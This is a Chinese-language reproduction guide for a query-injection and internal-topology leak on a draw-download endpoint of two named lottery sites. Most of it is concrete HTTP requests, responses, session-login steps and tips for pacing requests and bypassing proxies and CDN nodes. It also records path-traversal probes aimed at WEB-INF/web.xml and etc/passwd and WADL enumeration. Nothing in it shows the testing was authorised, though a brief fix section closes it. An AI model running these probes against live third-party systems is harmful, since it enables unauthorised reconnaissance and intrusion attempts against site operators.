# TCG LGS /lgw/draw/download/numero/{gameId}：Merchant 未校验拼接 → 内部请求 query 注入 + 内网拓扑泄露（78hk / 88tvb 双实例）

## 1. 原理

`GET /lgw/draw/download/numero/{gameId}` 在服务端用 `String.format` 把 query 参数 `Merchant` 原样拼进内部请求：

    http://TCG-LOTTERY03:7001/lds-service-service/<context>/draw/numero_history/{gameId}?merchant=%s

Merchant 既不在白名单内校验、也不做 URL 编码。因此：

- 未编码的 `&` 直接成为内部 URL 的 query 分隔符 → 可向内部请求追加任意参数（query 参数注入原语）；
- URI 解析失败时容器把完整内部 URL 打进错误体 → 稳定回吐内网主机名、端口、服务上下文路径（拓扑泄露）；
- 回显随输入长度/内容变化（index 数字、URL 字面量都变），可当作内部拼接面的 oracle。

影响边界（实测判定，勿过度宣称）：内部 LDS 服务对未知参数静默忽略；重复 `merchant` 取第一个值，无法覆盖上游已写入的值；未观察到任何业务分叉。故定位为「注入原语 + 拓扑泄露」。

## 2. 前置条件

### 实例一：78hk.top（需会话）

1. 一个有效 /lgw 会话：
   - `GET /lgw/sessions/key/rsa?t=<毫秒>` 取当轮 RSA 模数；
   - `POST /wps/session/login`，使用站点自身 encrypt.js 的 {RSA,DES} 信封与 X-RSA 头，报文头 `Merchant: <merchantCode>`，返回裸 token（**不加 Bearer**）；
   - `POST /lgw/sessions`，头 `Merchant: <merchantCode>`，体 `{"token":"<token>","merchant":"<merchantCode>"}` → 200/0B，完成 wps→lgw 桥接。
2. 会话活性正控：`GET /lgw/accounts?prizeMode=Elott` → 200/64B 且 `activeFlag=1`。
3. 执行机：`curl --noproxy '*' -4 -k --path-as-is`，单线程、间隔 ≥1.9s。
4. gameId 必须挑一个有真实数据的期号（本例 307）。gameId=4 恒 500/71B，无分辨力。

### 实例二：88tvb.win（零凭据，优先试）

1. **无需任何 Authorization / Cookie / 注册账号**；仅可选头 `Device: web`、`Language: CN`。
2. `Merchant` 值（如 `88tvbhkdf1`）是前端 bundle 硬编码的公开商户码，不是凭据。
3. `curl -4 -sk --noproxy '*' --path-as-is`，间隔 ≥1.7s，只请求主站。
4. 有数据的期号如 902；基线返回 5 行开奖历史才叫有效基线。

## 3. 复现（判据链，顺序不可改）

### 步骤 0：基线（有数据才叫基线）

实例一：

    GET /lgw/draw/download/numero/307?Merchant=<merchantCode>&size=5
    Header: Authorization: <token>; Merchant: <merchantCode>; Device: web; Language: zh-CN
    → 200 / 98B，5 行期号+号码

实例二：

    GET /lgw/draw/download/numero/902?Merchant=88tvbhkdf1&size=5
    Header: Device: web; Language: CN
    → 200 / 133B / application/octet-stream
      content-disposition: attachment; filename="TC11X5 history draw number.txt"
      1002261649 06,08,04,05,10
      1002261648 09,08,06,11,03
      ...

### 步骤 1：决定性直证（Merchant = <merchantCode>&x=1 + 尾随空格）

    GET .../numero/902?Merchant=<merchantCode>%26x%3D1%20&size=5
    → 500 / 203B
    {"success":false,"errorCode":"UNKNOWN_ERROR","message":"Illegal character in query at index 103: http://TCG-LOTTERY03:7001/lds-service-service/.../draw/numero_history/902?merchant=<merchantCode>&x=1 "}

判据（三层同时成立）：
1. 注入的 `&x=1` 原样出现在内部 URL 字面量里，且位于 `merchant=<merchantCode>` 之后作为**独立 query 参数** ⇒ Merchant 未经白名单校验、未经 URL 编码即被 String.format 拼进内部请求；
2. 同一条错误体回吐内网主机名 `TCG-LOTTERY03`、端口 `7001`、内部上下文路径 ⇒ 内网拓扑与内部路由结构泄露；
3. `Illegal character ... at index N` 精确指向收尾空格，说明服务端在做 URI 解析时才失败 ⇒ 拼接发生在构造 URI 的那一刻，注入点确定。

78hk 实例同法：`%26x%3D1%20` → 500/200B，index 100。

### 步骤 2：等长对照（排除"回显是固定模板"）

    GET .../307?Merchant=<merchantCode>zzzzz%20&size=5      # 同长、无 &
    → 500 / 201B，尾部只有 merchant=<merchantCode>zzzzz ，**没有**新增内部参数

⇒ 回显随输入变化，只有含 `&` 的形态会多出内部 query 参数。

### 步骤 3：分隔语义双向对照（证明 `&` 真的生效）

    GET .../307?Merchant=<merchantCode>%26x%3D%27&size=5    # & 之后的 ' 进新参数值
    → 200 / 98B（等同基线）
    GET .../307?Merchant=<merchantCode>zzxzz%27&size=5      # 无 & 时 ' 直接被 URI 解析器拒
    → 500 / 71B UNKNOWN_ERROR

### 步骤 4：影响边界（把"能改业务"证否）

    GET .../307?Merchant=<merchantCode>%26merchant%3Dzzz9q7&size=5
    GET .../307?Merchant=<merchantCode>%26zzz%3D1&size=5
    → 均 200 / 98B，与基线逐字节同构

⇒ 内部服务忽略未知参数；重复 merchant 取第一个，覆盖不了上游值。

### 步骤 5：88tvb 实例的补充对照（2026-11-11）

- `gameId=abc` → 500/116B `java.lang.NumberFormatException: For input string: "abc"`（gameId 走 Integer 强转，排除注入来自 gameId）
- `gameId=%252e%252e%252f...` → 500/148B NumberFormatException（只做一次解码后立刻 Integer.parseInt）
- `gameId=902%2f..%2f..%2fWEB-INF%2fweb.xml` → 500/174B `null for uri: http://www.88tvb.win:80/lgw-service/.../draw/download/WEB-INF/web.xml?...`（穿越只改写 Jersey 路由，未落文件系统）
- 深穿越 `..%2f×5 etc%2fpasswd` → Cloudflare 400/155B，未到 Jersey
- `size=0` → 200 / 0B 空附件（size 被当行数用，合法空集）
- WADL `GET /lgw/application.wadl`（带 `Merchant` 头）→ 200 / 99497B，Jersey 1.18.1，209 条 resource；全量筛 mediaType，唯一 `application/octet-stream` 就是本端点，不存在其它 `draw/download/*` 变体

## 4. 判读速查

| 现象 | 结论 |
|---|---|
| 200 + N 行期号/号码 | 基线有效，gameId 有数据 |
| 500 + Illegal character in query at index N + 内部 URL | 命中：拼接面确认 |
| 500 但内部 URL 里没有新增参数 | 只是长度/字符差异，未注入 |
| 200 且与基线逐字节同构 | 参数被内部服务忽略，无业务影响 |
| 401/0B | 会话未桥接或 token 失效（先跑 /lgw/accounts 正控） |

## 5. 失败常见原因

- 走了本机代理：必须 `--noproxy '*'`；否则可能 000/TLS EOF 或 body 被改写。
- 解析到 CDN 另一节点：强制 `-4`。
- curl 把 query 归一化/二次编码：加 `--path-as-is`，payload 手工写 `%26`/`%3D`/`%20`。
- gameId 取到无数据期号（如 4）：恒 500/71B，会误判为"没打通"。
- Merchant 头与登录租户不一致 → 租户路由错，回显与基线都不可比。
- 未完成 `POST /lgw/sessions` 桥接：/lgw 侧 401/0B（仅限需要会话的实例）。
- **先按零凭据试一发**：88tvb 实例无需会话；若直接套 78hk 的会话前置，会误以为打不通。

## 6. 修复建议

- Merchant 必须做白名单/正则校验，且拼接前 `URLEncoder.encode(value, UTF-8)`。
- 内部请求改用 URI builder 的 query 参数 API，禁止字符串 `String.format` 拼 URL。
- 生产错误体不回显内部 URL；统一错误码，内部细节只进服务端日志。